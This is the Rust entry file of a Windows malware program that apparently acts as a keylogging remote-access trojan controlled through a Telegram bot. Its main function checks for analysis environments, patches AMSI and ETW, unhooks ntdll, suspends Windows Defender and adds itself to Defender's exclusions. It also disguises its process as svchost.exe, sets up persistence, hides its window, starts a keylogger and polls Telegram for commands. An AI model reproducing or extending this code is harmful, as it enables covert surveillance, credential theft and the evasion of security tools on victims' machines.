#![windows_subsystem = "windows"]
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;

fn main() {
    // BUGFIX: mutex single-instance — prevents double-spawn
    unsafe {
        use windows::Win32::System::Threading::CreateMutexW;
        use windows::Win32::Foundation::GetLastError;
        use windows::core::w;
        let mutex = CreateMutexW(None, true, w!("Global\\binevinline-mutex"));
        if mutex.is_invalid() || GetLastError().0 == 183 {
            return;  // ERROR_ALREADY_EXISTS — another instance running
        }
        std::mem::forget(mutex);  // keep alive for process lifetime
    }

    if !core::defense::safe_to_run() { return; }

    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
        core::defense::unhook_ntdll();
    }

    core::defense::suspend_defender_engine();

    if let Ok(exe) = std::env::current_exe() {
        if let Some(path) = exe.to_str() {
            core::defense::add_defender_exclusion(path);
        }
    }

    let _ = core::defense::protect_process();
    core::defense::rename_peb("svchost.exe");

    features::persist::setup_persistence();

    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { let _ = ShowWindow(hwnd, SW_HIDE); }
    }

    let client_for_kl = reqwest::blocking::Client::new();
    features::keylogger::start_keylogger(client_for_kl);

    thread::spawn(|| { telegram::poll_bot(); });

    loop { thread::sleep(Duration::from_secs(60)); }
}
